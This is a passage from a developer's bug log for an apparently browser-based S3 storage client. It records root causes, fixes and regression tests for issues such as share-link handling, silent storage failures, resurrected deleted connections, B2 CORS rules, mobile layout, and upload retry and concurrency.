`Browser` is mounted, so there is no self-inflicted hash churn to react to, and a
pasted link must never swap the credentials of a live session out from under an
in-flight operation.

**Limit, deliberately not fixed.** Re-entering a URL *identical* to the current
one fires no event at all — not even `hashchange`. Nothing can be done from
JavaScript; the changelog says to reload. Fix 2 covers the common shape of it.

**Why it wasn't caught earlier.** Pre-existing since share links shipped;
v1.38.4 had no `hashchange` listener either, and the release that surfaced it did
not touch `url-params.js`, `CredentialForm.jsx`, or `s3-client.js`. Every test —
component and e2e — navigated to the link as a *fresh page load*, which is the
one path that works. Nothing exercised "app already loaded, then the URL
changes." My own first reproduction hit the bug exactly, and I dismissed it as a
harness artifact because it contradicted what I expected.

**Test case.** `test/components/app.test.jsx` — "a share link pasted while the
app is already open is applied": mount with an empty hash, assert the form is
empty, set the hash and dispatch `HashChangeEvent`, assert all four fields
populate. Fails against the pre-fix build. Paired with "a hashchange carrying no
connection details leaves the form alone", a guard that a `#prefix=` rewrite does
not disturb the form (passes either way — it guards the fix, it does not
reproduce the bug). `test/e2e/browser/profiles.test.mjs` — "BUG-047 — a share
link survives disconnect": in a real browser, load via a share link, connect,
disconnect, and assert endpoint/bucket/keyId survive. Fails against the pre-fix
bundle.

---

## BUG-046 — Saving a profile blanks the credential form when the storage write silently fails

**Date:** 2026-07-26

**Symptom:**
On the splash screen: type endpoint, bucket, key ID, and secret key; click "Save as profile…"; name it; click Save. In Safari private browsing, with site data blocked for the origin, or under storage quota exhaustion, the endpoint, bucket, key ID, and provider fields cleared instantly — the secret key was the only field left standing. `canSaveProfile()` then evaluated false against the now-empty fields, disabling the Save button, so the user could not even retry without retyping everything from scratch.

**Root cause:**
`handleSaveProfile` (`src/components/App.jsx`) persists a credential and a connection via `saveCredentialRecord`/`saveConnectionRecord`, both of which write through `safeSetRaw` — a wrapper that deliberately swallows `localStorage.setItem` exceptions (private browsing, blocked site data, and quota exhaustion all throw there) so the app degrades instead of crashing. After those writes, the handler re-read its own write back from storage to build the `credentials`/`liveFormData` state used to repopulate the form: `const saved = updated.find(c => c.id === id); const creds = { ...saved, secretKey: ... };`. When the write silently didn't land, `updated` (from `listResolvedConnections()`) had no matching row, `saved` was `undefined`, and `{ ...undefined }` evaluated to `{}` — collapsing `creds` to just `{ secretKey }`. `setSelectedConnectionId(id)` then changed `CredentialForm`'s `key` prop, forcing an immediate remount against that blanked `initial`. Confirmed by reading `safeSetRaw`'s try/catch (`storage.js`) and `findOrCreateCredential`/`saveConnectionRecord` (`connections.js`), which both return valid in-memory objects regardless of whether the underlying write succeeded — and by a component test that stubs the write to throw and observes the blank exactly as described.

**Fix:**
Build the post-save `credentials`/`liveFormData` object from the in-memory `cred` (returned by `findOrCreateCredential`, always defined) and `conn` (the object the handler itself constructed, always defined) instead of reading the write back from storage. The constructed shape matches `resolveConnection()`'s field set exactly (`id`, `name`, `bucket`, `capabilities`, `credentialId`, `endpoint`, `keyId`, `provider`, `regionOverride`) plus `secretKey`, so `CredentialForm` receives an identical shape whether or not the write actually landed. `capabilities` mirrors the same `existing`-based branch the handler already uses to decide whether this is a create or an update.

**Why it wasn't caught earlier:**
This handler had already been reviewed five times across the connection-model whole-branch review (the original task review, plus rounds 1–4 of the review's own fix cycle), and every pass asked "which records exist and are they consistent with each other" — never "what does this handler do when one of its own writes silently fails." The storage layer's core design (swallow write errors, degrade gracefully) is exactly what makes this module unusually prone to that class of bug: every write is a potential silent no-op, but nothing in the surrounding code is written defensively against that possibility unless someone asks the question directly. There was also zero test coverage anywhere in the suite for a throwing `localStorage` — private browsing and quota exhaustion are both hazards the codebase explicitly designs for elsewhere (`FileBanner.jsx` names private browsing directly), but no test had ever simulated the write actually failing.

**Test case:**
`test/components/app.test.jsx` — "App — a storage write that silently fails does not blank the form (BUG-046)": stubs `Object.getPrototypeOf(localStorage).setItem` (not the instance property — jsdom's `Storage` is a legacy platform object where instance-level assignment silently stores a literal key named `"setItem"` instead of overriding the method, confirmed by direct experiment) to throw, drives the splash form and the ProfilePicker "Save as profile…" flow, and asserts the endpoint/bucket/key-ID inputs still hold their typed values afterward. Fails against the pre-fix commit with the endpoint reading back as `''`; passes after. Restores the prototype method in `finally`, since the stub sits on state shared by every other test in the file.

---

## BUG-045 — Deleting a connection resurrects it as a phantom on the next reload

**Date:** 2026-07-26

**Symptom:**
On the `connection-model` branch, deleting a saved connection did not stay deleted. The most ordinary sequence reproduced it: connect to a bucket, save the connection under a name (e.g. "My Bucket"), delete it, reload the page. The connection reappeared under a new, auto-generated id and a generic auto-generated name instead of the one the user had given it — the delete silently didn't stick.

**Root cause:**
Three successive attempts at the surrounding migration logic each answered the same underlying question — "is this user already on the connection model, so the legacy flat-key migration chain should not run?" — by *deriving* it from mutable evidence instead of *recording* it as a fact:

1. The original form of this class of bug: `migrateProfilesToConnections()` used `connections.length > 0` as its "already migrated" sentinel. Deleting the last connection emptied the list, making the next mount look "unmigrated" and resurrect every deleted connection from the never-deleted `s3b_profiles` record. Fixed by introducing an explicit `s3b_connections_migrated` marker for *that* function's own guard.
2. `migrateProfilesFromLegacy()` was then wired in ahead of `migrateProfilesToConnections()` to restore migration for users who never reached the `s3b_profiles` stage. Gating it on the marker alone broke for a connection created via `handleSaveProfile` (which never sets the marker) once the user reloaded before ever triggering a real migration — same resurrection, different trigger.
3. `hasMigratedConnections()` was widened to `marker set OR connections.length > 0`, fixing case 2 — but the `connections.length > 0` arm reintroduced exactly the same conflation as the original bug, one level up: `deleteConnectionRecord` empties the connection list, so deleting the *only* connection a user had ever saved (regardless of whether the marker had ever been set) flipped this predicate back to `false`, and the legacy chain resurrected it from the flat credential keys `saveCredentials()` leaves behind on every connect.

Confirmed via a reproduction script and an automated test (`test/components/app.test.jsx`, "F1 round 4"): fresh install → connect → save a connection → delete it → reload produced a new connection with a fresh id and a generated name in place of the deleted one.

**Fix:**
Stopped deriving the fact and started recording it. `saveConnectionRecord()` (`src/lib/connections.js`) now sets the `s3b_connections_migrated` marker itself, unconditionally, the instant any connection is created — whether by `migrateProfilesToConnections()`'s conversion loop or by `handleSaveProfile`. `hasMigratedConnections()` still checks the marker first and falls back to `connections.length > 0` only for records written by a build predating this fix; that fallback is documented as non-monotonic (it can flip back to `false` after a delete) precisely so a future change doesn't rely on it as authoritative. `migrateProfilesToConnections()`'s own guard is untouched and stays marker-only.

**Why it wasn't caught earlier:**
Every unit test in the suite exercised a single function or a single mount in isolation. This class of bug lives entirely in a *sequence* — connect, then save, then delete, then reload — spanning three functions across two modules and a component's mount effect. No single-function test can see a predicate that is correct at every point it's checked in isolation but wrong once the operations are composed in the order a real user performs them. Three rounds of code review each caught the case immediately in front of them (missing-case reviews) rather than the structural pattern (a derived, non-monotonic predicate standing in for a recorded fact) until an adversarial fourth-round review looked for the pattern itself instead of another missing case.

**Test case:**
`test/components/app.test.jsx` — "App — a deleted connection does not resurrect after this sequence: connect, save, delete, reload (Finding A, F1 round 4)": seeds live flat credential keys, saves a real connection via `saveConnectionRecord`, deletes it via `deleteConnectionRecord`, mounts `App` once (the actual mount-effect ordering), and asserts the connection list stays empty and no phantom `s3b_profiles` record is written. Failed against the pre-fix commit (`5797003`) with a resurrected connection; passes after.
`test/connections.test.js` — `hasMigratedConnections` describe block: direct unit coverage of both arms of the predicate (marker-only, connections-only, neither, and an orphaned connection whose raw record counts even though the resolved view filters it out) — previously had no direct test at all, which is how the predicate passed review three times without one.

---

## BUG-044 — In-app changelog truncates every wrapped bullet (#50)

**Date:** 2026-07-26

**Symptom:**
The ChangelogModal showed each release's bullets cut off at their first physical line — e.g. the v1.38.0 bullet ended mid-parenthetical at "(connect screen,". All 128 entries were affected; ~20 KB of changelog text was silently missing from the bundle.

**Root cause:**
`parseChangelog()` in `build.mjs` recognized only lines starting with `- ` (bullets) or `**…**` (group headers). A bullet wrapped across multiple physical lines — the normal formatting for every long CHANGELOG.md entry — had its indented continuation lines match neither pattern, so they were dropped. `src/lib/changelog.js` is generated from this parse, and the modal renders the generated data.

**Fix (v1.38.2):**
Continuation lines (non-empty, not a bullet, not a group header, not a `---` rule) now append to the most recent bullet, joined with a space and with the same backtick stripping. Fix is in the parser, so a rebuild repairs the entire history at once.

**Why it wasn't caught earlier:**
The generated file *looked* complete — every bullet was present, just truncated — and no test compared the generated text against the source CHANGELOG.md content. Existing changelog tests asserted structure (version/date/entry presence), not fidelity. Found by code review during the v1.38.0 release, when that entry's cut was unusually visible.

**Test case:**
`test/build.test.js` (#50 describe): the generated `changelog.js` entry for v1.38.1 must contain text that only exists on a continuation line (`x-amz-meta-file-mtime`) and must not end at its first physical line.

---

## BUG-043 — Setup Guide CORS command rejected by B2: wildcard in ExposeHeaders

**Date:** 2026-07-26

**Symptom:**
Copy-pasting the B2 Setup Guide's `aws s3api put-bucket-cors` command verbatim failed with `An error occurred (InvalidRequest) when calling the PutBucketCors operation: illegal '*' in an exposeHeaders value.` Reported live by the operator while configuring a newly created B2 bucket — the guide's command was unusable on the provider Bucketer targets most.

**Root cause:**
`corsJson()` in `src/lib/cors-config.js` emitted `x-amz-meta-*` in `ExposeHeaders` unconditionally (added by BUG-028 so stored object metadata is readable from the browser). B2 permits wildcards in `allowedHeaders` but rejects them in `exposeHeaders`; AWS S3 accepts both, which is why the config validated there. Confirmed by the live PutBucketCors error against `s3.us-west-000.backblazeb2.com`.

**Fix (v1.38.1):**
`corsJson(origin, provider)` is now provider-aware: for `PROVIDERS.B2` it replaces the `x-amz-meta-*` wildcard with the explicit meta headers the app reads — `x-amz-meta-${CONTENT_HASH_KEY}` and `x-amz-meta-${FILE_MTIME_KEY}` (derived from constants so they cannot drift). All other providers keep the wildcard, since Browser's metadata panel displays arbitrary `x-amz-meta-*` keys and the move pipeline preserves `head.Metadata`, both of which need the wildcard where it is legal. Known trade-off: on B2, third-party metadata beyond those two headers stays invisible to the browser (it already was — the guide's config had never applied successfully on B2).

**Why it wasn't caught earlier:**
BUG-028's fix was validated against providers that accept the wildcard; no test executed the generated config against a real B2 `PutBucketCors`, and the unit tests asserted the wildcard's *presence* (the BUG-028 regression test) but nothing about per-provider legality. The e2e mock S3 server does not model provider-specific CORS-rule validation.

**Test case:**
`test/cors-config.test.js` (BUG-043 describe): for provider `'b2'`, no `ExposeHeaders` value may contain `*`, and both explicit meta headers must be present; non-B2 providers must retain `x-amz-meta-*` (BUG-028 preserved). `test/components/setup-guide.test.jsx`: the rendered B2 guide command contains no `x-amz-meta-*` and includes both explicit headers.

---

## BUG-042 — Mobile: long filenames push the actions column off-screen (name column cannot shrink)

**Date:** 2026-07-12

**Symptom:**
Reported from a real device (Firefox Android) reviewing v1.37.3: in the file listing, part of the rename button was cut off and the remaining per-row actions were only reachable by scrolling the table sideways — the exact symptom #49 was meant to fix, but only for rows with long filenames.

**Root cause:**
The desktop name-truncation treatment (`.file-name` = inline-block + `white-space: nowrap` + `max-width: 100%`) cannot shrink inside an auto-layout table: a percentage max-width is circular during table intrinsic sizing, so the name column's min-content width is the **full nowrap filename width**. One long filename (e.g. 64 chars ≈ 437px) forces the whole table to ~690px on a 393px viewport, pushing the actions column off-screen. Probe-verified **identical on Chromium and Firefox** (689 vs 690px) — an engine-neutral CSS-table property, not the suspected Gecko quirk.

**Fix (v1.37.5):**
At ≤640px, filenames wrap instead of truncating: `.col-name { overflow-wrap: anywhere; }` + `.file-name { white-space: normal; }`. `overflow-wrap: anywhere` reduces the name cell's min-content contribution to ~one character, so the table always fits; long names break (preferring hyphen/word boundaries) across lines.

**Why it wasn't caught earlier:**
Two test blind spots. (1) All #49 e2e fixtures and manual screenshots used short filenames (`reflow.txt`, `notes.txt`) — the failure needs a single filename whose nowrap width exceeds the viewport. (2) The spec's page-level guard (`document.documentElement.scrollWidth <= innerWidth`) cannot see it: an inner wrapper scrolls, not the document, so only per-button bounding-box assertions catch this class of overflow.

**Test case:**
`issue-49-mobile-actions` now seeds a 64-char filename and asserts every action button in that row has a bounding box inside the Pixel-5 viewport. Verified red on pre-fix CSS (button at x=576 on a 393px viewport) → green with the fix, on Firefox (reported engine) and Chromium.

---

## BUG-041 — Drag-drop upload dies silently when FileSystemEntry resolution fails (WebKit)

**Date:** 2026-07-12

**Symptom:**
In WebKit, drag-dropping files onto the app did nothing — no upload, no error. Surfaced as the two deterministic WebKit e2e failures (`issue-2-drop-destination`, `issue-4-refresh` part 2) that were initially skipped as "harness emulation gaps"; the containerized WebKit loop (#47) allowed a proper diagnosis, which proved the app itself was at fault.

**Root cause:**
Both drop handlers (`Browser.jsx handleTableDrop`, `useWindowDragDrop.js handleWindowDrop`) prefer the `webkitGetAsEntry()` path and fall back to `dataTransfer.files` only when **no** item yields an entry. Probed per engine: Chromium returns `null` entries for synthetic DataTransfers (→ fallback works), but WebKit returns **truthy** entries (`isFile=true`, correct name) whose `.file()` callback then errors `NotFoundError`. `collectFileEntries` skips unreadable files, resolving `[]`, and `if (fileEntries.length)` + `.catch(() => {})` swallowed the drop with no user feedback — a silent-failure path for ANY entry-resolution failure, not just synthetic drops.

**Fix (v1.37.4):**
Extracted the duplicated resolution logic into `resolveDroppedFiles(dataTransfer)` in `src/lib/file-entries.js`: entries path first (preserves folder structure), but when it yields nothing or rejects, fall back to the synchronously-snapshotted flat `dataTransfer.files` list. Both handlers now share it. Also removed the three WebKit e2e skips; B7 (presigned download) was separately rewritten to assert the app's network-level contract (presigned GET status/disposition/bytes) instead of Playwright's engine- and state-dependent `download` event — instrumentation showed WebKit ignores the cross-origin `download` attribute and, right after an upload, navigates instead of converting the `attachment` response, so the event never fires there.

**Why it wasn't caught earlier:**
The failure needed WebKit + an entries-path failure, and every failure mode was silenced (`() => resolve()` skip, `.catch(() => {})`, `if (length)`). WebKit could not run locally until #47, and once CI showed the failures they pattern-matched to "synthetic-event emulation gap" — the initial skip reasons were plausible but wrong. Only a per-engine probe of each link in the chain (constructor → items.add → DragEvent init → getAsEntry → entry.file()) isolated the real break.

**Test case:**
Unit: `test/file-entries.test.js` — `resolveDroppedFiles` falls back to `files` when a truthy entry's `.file()` errors (the exact WebKit shape), when entries are null (Chromium shape), and on degenerate inputs. Structural: `source-invariants.test.js` requires both drop handlers to use `resolveDroppedFiles`. E2E: the previously-skipped specs now run and pass on WebKit (container + CI), skip-free.

---

## BUG-040 — Mobile: file-table per-row action buttons unreachable (actions column overflow)

**Date:** 2026-07-11

**Symptom:**
On a phone viewport, the file-table actions column ran past the right edge, so the per-row buttons (properties, rename, download, copy link, move, delete) could not be tapped. Only batch selection + the toolbar worked on mobile (BUG-039 fixed those). Opening the copy-link popover from a row would also have overflowed both screen edges (~445px wide, anchored).

**Root cause:**
The table had no mobile layout: every non-name column is `white-space: nowrap`, and the six action buttons cannot wrap because JSX emits them with no whitespace between elements — inline-blocks with no text between them have no soft-wrap opportunities, so the actions cell has a fixed ~230px min width that pushed rows past a 393px viewport. The anchored popover (`right: 0`, content up to ~445px wide) is simply wider than a phone.

**Fix (v1.37.3):**
At ≤640px: hide the two Modified date columns; wrap the row's buttons in an inline `.row-actions` span that becomes a `flex-wrap` container on mobile (with `min-width: 9.5rem` on the cell) so buttons wrap 3–4 per line; enlarge tap targets; re-position the copy-link/share popover as a `position: fixed` lower-viewport sheet. `SortTh` gained a `colClass` passthrough so the Modified header is hideable by class. Desktop rendering unchanged.

**Why it wasn't caught earlier:**
Two reasons. (1) Same as BUG-039: no mobile testing existed until the cross-engine e2e matrix. (2) More subtle: the existing e2e specs click per-row buttons with `{ force: true }`, which bypasses Playwright's actionability checks — so the mobile matrix stayed green while the buttons were off-screen. Force-clicks silently mask reachability regressions.

**Test case:**
`test/e2e/browser/issue-49-mobile-actions.test.mjs` (Pixel 5 emulation): asserts no horizontal page overflow, that every file-row and folder-row action button's bounding box sits inside the viewport, per-row delete end-to-end against the mock bucket, and the copy-link popover opening within viewport bounds — all **without** `{ force: true }`. Failed before the fix (button at x=419 on a 393px viewport; popover at x=−128, w=444.75); passes after.

---

## BUG-039 — Mobile: header controls and modal buttons unreachable (no responsive layout)

**Date:** 2026-07-11

**Symptom:**
On a narrow (phone) viewport, a user could not disconnect, delete, or move: the header's Disconnect / Copy link / Find duplicates buttons ran off the right edge, and the Delete / "Move here" confirmation buttons in modals could not be tapped.

**Root cause:**
Bucketer had no responsive CSS at all (only a dark-mode media query). `.app-header` is a no-wrap flex row; on a narrow viewport its controls overflowed horizontally off-screen. That header overflow also forced the whole document wider than the viewport, which displaced the `position:fixed` centered modals so their action buttons fell outside the visual viewport — unreachable by tap (and by Playwright).

**Fix:**
Added the app's first responsive breakpoint (`@media (max-width: 640px)`): `.app-header` wraps its controls (dropping the flex spacer that would otherwise break wrapping), and `.modal-dialog` is capped to the viewport (`max-width: min(94vw, 480px)`, `max-height: 88vh`, `overflow-y: auto`) so a modal always fits and its footer stays reachable.

**Why it wasn't caught earlier:**
The app was only ever tested and used on desktop; there was no mobile/responsive e2e until the cross-engine matrix added Pixel-5 / iPhone-13 device profiles, which immediately surfaced these as 6 failing specs.

**Test case:**
The browser e2e suite under `E2E_DEVICE="Pixel 5"` / `"iPhone 13"` — batch delete/move, move-via-picker, delete, versioning delete-marker/undelete, and post-disconnect form all failed before the shell fix and pass after. Run: `E2E_ENGINE=chromium E2E_DEVICE="Pixel 5" node test/e2e/run.mjs browser` (35/35).

---

## BUG-038 — PDF preview renders blank in Firefox (sandboxed iframe blocks pdf.js)

**Date:** 2026-07-11

**Symptom:**
Previewing a PDF showed a blank preview in Firefox (desktop). It rendered fine in Chromium-based browsers. A user was confident it used to work — a regression.

**Root cause:**
PDFs preview in an `<iframe class="preview-pdf" sandbox="">` (`PreviewMedia.jsx`). An empty `sandbox=""` disables scripts in the frame. Firefox renders PDFs with its script-based **pdf.js** viewer, so with scripts blocked it cannot run and nothing renders. Chromium uses a native (non-JS) PDF viewer, so it was unaffected — which is why it went unnoticed. Introduced in v1.11.1 (commit `039599b`, "Sandbox PDF preview iframe"), which added `sandbox=""` as a security hardening; PDF preview originally shipped with no sandbox (`a6195e7`) and worked in Firefox.

**Fix:**
Change the PDF iframe to `sandbox="allow-scripts"` — enough for Firefox pdf.js to run, while still blocking same-origin access, forms, top-navigation, popups, and plugins. Safe because (1) the preview URL is presigned with `ResponseContentType: 'application/pdf'` (`usePreview.js`), so the frame is served as a PDF and never interpreted as executable HTML, and (2) there is no `allow-same-origin`, so any script runs in an opaque origin with no access to our credentials, cookies, DOM, or storage.

**Why it wasn't caught earlier:**
The v1.11.1 hardening was validated in Chromium (which renders PDFs natively regardless of the sandbox), and the existing `preview-media` component test explicitly skipped the PDF case citing a jsdom iframe concern — so no test guarded the PDF iframe. The regression was Firefox-only and there was no cross-engine e2e.

**Test case:**
`test/components/preview-media.test.jsx` — "the PDF iframe sandbox permits scripts so Firefox pdf.js can render": mounts `PreviewMedia kind="pdf"` and asserts the iframe sandbox is absent or includes `allow-scripts` (red on `sandbox=""`, green on `allow-scripts`). Plus `test/e2e/browser/pdf-preview.test.mjs` verifies the full connect→preview pipeline produces a script-permitting iframe fed a presigned PDF URL, running under Firefox as well as Chromium. (Pixel-level PDF rendering is not automatable in Playwright's bundled browsers; the definitive visual confirmation is a manual open in real Firefox.)

---

## BUG-037 — Cancelling a delete/move during its final batch group falsely reports "Cancelled"

**Date:** 2026-07-08

**Symptom:**
When the master-queue cancellation feature (v1.35.0) was first wired, a delete or move that received a cancel request while its *last* batch group was already in flight completed all its work but reported the operation as **cancelled** — the row read "Cancelled — deleted N of N" for an operation where nothing was actually skipped. Users would think objects were left behind when the operation had in fact finished cleanly.

**Root cause:**
The delete engine's batch loop checked `shouldCancel()` after each group of `CONCURRENCY` batches and, if true, set `cancelled = true` and broke. When the request arrived during the final group, the check fired after that group completed — but the loop was about to exit anyway, so `cancelled` was set despite zero remaining work. The contract is that `cancelled: true` must mean work was genuinely skipped.

**Fix:**
Guard the flag with a remaining-work check: `if (shouldCancel() && i + CONCURRENCY < batches.length) { cancelled = true; break; }`. A cancel during the final group now reports `cancelled: false` (a clean completion). The move/copy engine's per-item worker model was already correct by construction (it checks at claim time, so once all items are claimed the workers exit via the loop condition without flipping the flag).

**Why it wasn't caught earlier:**
The feature was new; the first cancellation tests only exercised a cancel arriving with multiple groups still pending (the common case), where the flag is correct. The single-group / final-group boundary is the edge that the "check after the group" structure got wrong.

**Test case:**
`test/delete-queue.test.js` — "cancel arriving during the final batch group reports cancelled=false (nothing skipped)": 2000 keys → one batch group; the cancel flag flips as soon as deletions report, but no further group exists to skip, so `done.cancelled === false` and `done.deleted === 2000`.

---

## BUG-036 — Task store notifies subscribers twice when a task with pending progress is removed

**Date:** 2026-07-08

**Symptom:**
Removing (dismissing) a master-queue task that still had a coalesced progress update pending fired the store's subscribers **twice** for one logical removal — once with the task still present (the flushed pending patch) and once with it gone. A single "Dismiss" produced two React renders; the intermediate render briefly showed the task with stale progress.

**Root cause:**
`remove(id)` calls `batcher.flush()` first (to apply any pending patches before dropping the task, so a queued patch can't resurrect a removed entry), then filters the task out and calls `emit()`. The internal `setItems` adapter passed to the update-batcher itself calls `emit()`, so when pending patches existed the flush emitted once and the subsequent filter emitted again.

**Fix:**
Add a `suppressEmit` flag set around the internal flush inside `remove()`: the pre-remove flush applies pending patches silently, and the single post-filter `emit()` is the one notification. `remove()` is one logical event and now notifies exactly once. The flag is reset before the notifying `emit()` and cannot leak (the only code between set and reset is a pure array patch-merge that cannot throw in practice).

**Why it wasn't caught earlier:**
The store was brand-new; the initial "update for a removed task is dropped" test only asserted final store contents (`get().length === 0`), never the subscriber call count, so the extra notification was invisible to it.

**Test case:**
`test/task-store.test.js` — "remove with pending updates notifies subscribers exactly once": add a task, subscribe, queue a non-urgent `update`, then `remove`; assert the subscriber received exactly `[1, 0]` (one notification for the removal, none for the flushed patch).

---

## BUG-035 — ReferenceError on multipart completion for the non-probe path (manual mode, small multipart, sharded)

**Date:** 2026-06-30

**Symptom:**
A multipart upload that did **not** run the throughput probe — manual concurrency mode, an adaptive upload with fewer than 20 parts, or the new sharded path — threw `ReferenceError: probeResolved is not defined` at the very end of `uploadMultipart`, *after* `CompleteMultipartUpload` had already succeeded. The object landed on the server but the item showed as failed.

**Root cause:**
The BUG-033 refactor (v1.29.0) restructured the concurrency block and moved `probeResolved` from an outer `let probeResolved = null;` to a `const probeResolved` scoped **inside** the `if (shouldProbe)` block. The completion annotation `return { … probeResult: probeResolved ? … : null }` still references it at function scope. When `shouldProbe` is false, that block never executes and the identifier is out of scope → ReferenceError. Shipped in v1.29.0 and v1.30.0.

**Fix:**
Restore `let probeResolved = null;` at function scope and change the inner statement to a plain assignment (`probeResolved = resolveProbe(state);`).

**Why it wasn't caught earlier:**
`npm test` (unit + component) never executes `uploadMultipart` — it is a closure inside the `UploadQueue` component that needs the full upload flow against a live/mock S3 client. Only the **browser e2e** suite exercises it, and that suite is not run by the pre-push hook (and was itself red from an unrelated stale selector, masking its value). The probe path (adaptive, ≥ 20 parts) worked, so large adaptive uploads were unaffected — which hid the bug.

**Test case:**
The browser e2e multipart path (`test/e2e/browser/*.test.mjs`) exercises `uploadMultipart` end-to-end and now passes; a minimal block-scope repro confirmed both the fault and the fix. **Prevention: run `npm run test:e2e:browser` before shipping upload-path changes** (the unit/component suites structurally cannot cover the completion path).

---

## BUG-034 — One transient network error fails an entire large upload; "Retry" then re-uploads from zero

**Date:** 2026-06-30

**Symptom:**
A 235.7 GiB upload (all parts already transferred — progress showed full size) failed at the very end with `TypeError: "NetworkError when attempting to fetch resource."` (status `null`, requestId `null`). The only recovery offered was a "Retry" button that restarts the whole upload from zero.

**Root cause:**
Two independent gaps, both surfaced once uploads got fast (16 connections, ~16 min of transfer):
1. **No transient-error retry.** Each `UploadPartCommand` and the final `CompleteMultipartUploadCommand` used a raw `client.send()`. The AWS SDK's retry classifier does not treat a browser fetch `TypeError` ("NetworkError…" / "Failed to fetch") as retryable, and the project's `sendWithRetry` (throttling-only, and unused on the upload path) didn't cover it either. So one transient blip on any of ~1,900 parts — or on the single completion call — throws straight out and fails the entire upload.
2. **Failed-upload recovery was destructive.** A failed item's "Retry" button calls `handleRestart`, which aborts the multipart session (discarding every uploaded part) and re-uploads from scratch. The resume machinery (`handleResume` + `collectParts` → upload only missing parts) existed but was wired only to the `paused` re-select flow, never to failed uploads.

**Fix:**
1. Added `isTransientNetworkError` + `isRetryableUploadError` + `withUploadRetry` (exponential backoff + jitter, abort-aware) to `s3-retry.js`, and wrapped every `UploadPart` and `CompleteMultipartUpload` send (fresh **and** resume paths) with it.
2. On a multipart, non-permission failure, attach the surviving resume record to the failed item and offer a **Resume** button (upload only the missing parts), keeping **Restart** as the secondary action.

**Why it wasn't caught earlier:**
Small/fast test uploads rarely hit a transient network error, and the upload path had no retry test. The gap only bites on long, high-throughput, many-part uploads — which became common only after the connection/concurrency fixes (BUG-033 + the browser connection cap) made uploads fast. The destructive-Retry behaviour was masked because resume "worked" via the separate re-select flow.

**Test case:**
`test/s3-retry.test.js` — `isTransientNetworkError` recognises Firefox/Chromium/Safari fetch errors and excludes `AbortError`; `withUploadRetry` retries transient errors, gives up after `maxRetries`, and does not retry non-retryable or aborted operations. `test/components/upload-queue-ui.test.jsx` — a failed item with a resume record offers Resume; without one, only Retry.

---

## BUG-033 — Large part sizes silently collapse multipart upload concurrency to 1 (fully sequential)

**Date:** 2026-06-30

**Symptom:**
Uploading a large file (e.g. 20 GB) with a configured part size of 128 MiB uploaded its parts **one network request at a time** — fully sequential — even though a higher part concurrency (8) was selected. On a fast link this pinned per-file throughput to a single stream (~20 MB/s), and choosing a *larger* part size made it worse, not better. Multipart itself worked (parts uploaded, completed, saved); only the parallelism was missing.

**Root cause:**
`uploadMultipart` (and the resume path) bound part concurrency with `capConcurrencyByMemory(requested, partSize, perFileBudget)`, where `perFileBudget = MAX_ADAPTIVE_MEMORY_BYTES / activeFiles`. `MAX_ADAPTIVE_MEMORY_BYTES` was **200 MiB**. With a 128 MiB part size and one active file, `floor(200 MiB / 128 MiB) = 1`, clamping concurrency to 1 regardless of the user's explicit setting. The cap legitimately bounds resident ArrayBuffer memory, but its default was small enough that any user-chosen part size above ~100 MiB (the UI allows up to 512 MiB) collapsed concurrency toward a single sequential stream — silently overriding the user's choice.

**Fix:**
Raised the default budget to **1 GiB** (`DEFAULT_UPLOAD_MEMORY_MB = 1024`; `MAX_ADAPTIVE_MEMORY_BYTES` now derives from it) and exposed it as a user-tunable **"Upload memory budget (MiB)"** setting (`loadUploadMemoryMB`/`saveUploadMemoryMB`, range 64–8192, default 1024). Both the fresh and resume upload paths read the configured budget. At 128 MiB parts, a 1 GiB budget allows 8 concurrent parts.

**Why it wasn't caught earlier:**
`capConcurrencyByMemory` was unit-tested only with small (5/50 MiB) part sizes against an explicit 200 MiB budget, where the cap behaves benignly. No test exercised the *default* budget against a large, user-selectable part size, so the collapse-to-1 interaction was invisible. The part-size field (up to 512 MiB) and the memory budget were never tested together. Found by a real upload on the author's own machine.

**Test case:**
`test/concurrency-strategy.test.js` — "default budget keeps large (128 MiB) parts parallel": asserts `capConcurrencyByMemory(8, 128 MiB, MAX_ADAPTIVE_MEMORY_BYTES) >= 6`. Fails at the old 200 MiB default (yields 1), passes at 1 GiB (yields 8). Plus a `test/storage.test.js` round-trip for the new accessor and a `test/components/settings-panel.test.jsx` render assertion for the field.

---

## BUG-031 — Drag-and-dropped uploads always land at the bucket root, ignoring the current folder

**Date:** 2026-06-20 · **GitLab:** #2

**Symptom:**
While viewing a nested folder, dragging files or folders from the OS onto the app uploaded them to the bucket **root** instead of the folder being viewed. Uploading via the "Choose files" button (file picker) worked correctly and targeted the current folder.

**Root cause:**
`UploadQueue.jsx` exposes its `addFiles` function to the parent once, at mount: `useEffect(() => { onMount?.({ addFiles }); }, [])`. `App.jsx` stores that reference in `addFilesRef.current`. Because the effect has `[]` deps, the captured `addFiles` closure is the **mount-time** one, which closes over the mount-time value of `destinationPrefix` state (`''` = root). Every drag-and-drop path — the window overlay (`useWindowDragDrop.handleWindowDrop`) and the table drop (`Browser.handleTableDrop`) — routes through `addFilesRef.current`, so they always computed `destinationKey = '' + relativePath` and uploaded to root regardless of navigation. The file-picker path (`<input onChange={e => addFiles(...)}>`) calls the **current render's** `addFiles`, which reads the live `destinationPrefix`, which is why that path worked.

`Browser.jsx` had already encountered and documented this exact class of bug (its `prefixRef` exists specifically so onMount-exposed actions can read the live prefix "without stale-closure bugs"); `UploadQueue` did not apply the same pattern to `destinationPrefix`.

**Fix:**
Mirror `destinationPrefix` into a ref that is reassigned every render (`destinationPrefixRef.current = destinationPrefix`) and read `destinationPrefixRef.current` when computing `destinationKey` in `addFiles`. The captured closure now always sees the current destination.

**Why it wasn't caught earlier:**
The file-picker path (the one exercised in development and in the e2e suite via `setInputFiles`) uses the fresh closure and worked. No test drove the drag-and-drop upload path (window/table drop), which is the only one that goes through the stale `addFilesRef`. Reported by a real user (GitLab #2).

**Test case:**
`test/e2e/browser/issue-2-drop-destination.test.mjs` — navigate into `sub/`, dispatch a synthetic file `drop` on the Browser drop container (the `e.dataTransfer.files` fallback the OS uses), assert the object lands at `sub/dropped.txt`, never at the root. Verified to fail against the stale-closure version and pass with the ref.

---

## BUG-032 — A sub-folder created by an upload into the current view doesn't appear until reload

**Date:** 2026-06-20 · **GitLab:** #4 (part 2)

**Symptom:**
Uploading content that creates a **new sub-folder** in the folder you're currently viewing (e.g. dragging a folder `test/` into the current directory) did not show the new folder in the listing until the page was manually reloaded.

**Root cause:**
